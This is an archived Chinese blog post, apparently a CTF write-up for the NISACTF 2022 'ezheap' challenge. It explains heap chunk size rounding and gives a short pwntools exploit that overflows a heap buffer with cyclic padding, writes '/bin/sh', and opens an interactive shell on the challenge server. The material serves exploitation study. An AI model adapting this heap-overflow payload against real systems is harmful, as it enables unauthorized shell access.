---
title: PWN入门-堆溢出漏洞
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/03/03/PWN%E5%85%A5%E9%97%A8-%E5%A0%86%E6%BA%A2%E5%87%BA%E6%BC%8F%E6%B4%9E
published_at: '2024-03-03'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- PWN
summary: PWN入门-堆溢出漏洞[NISACTF 2022]ezheap实际堆栈分配大小计算式： 1real_size=(allocated_size+0x4+0x7)&~0x7 exp： 12345678910from pwn import
  *context(log_level='debug',os='linux',arch=...
license: 版权归原作者所有
content_hash: sha256:3dc6dd0d192ec7f69f50f5b3941428088c22fa186204920348e4c031edf6750a
---

> **原文标题**：PWN入门-堆溢出漏洞
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/03/03/PWN%E5%85%A5%E9%97%A8-%E5%A0%86%E6%BA%A2%E5%87%BA%E6%BC%8F%E6%B4%9E>
> **发布日期**：2024-03-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [NISACTF 2022]ezheap

实际堆栈分配大小计算式：

```c
real_size=(allocated_size+0x4+0x7)&~0x7
```

exp：

```python
from pwn import *
context(log_level='debug',os='linux',arch='i386')
p=remote("node5.anna.nssctf.cn",28346)
allocated_size=0x16
real_size=(allocated_size+0x4+0x7)&~0x7
heap_overflow=cyclic(real_size)
shellcode=b'/bin/sh\x00'
payload1=flat([heap_overflow,shellcode])
p.sendline(payload1)
p.interactive()
```
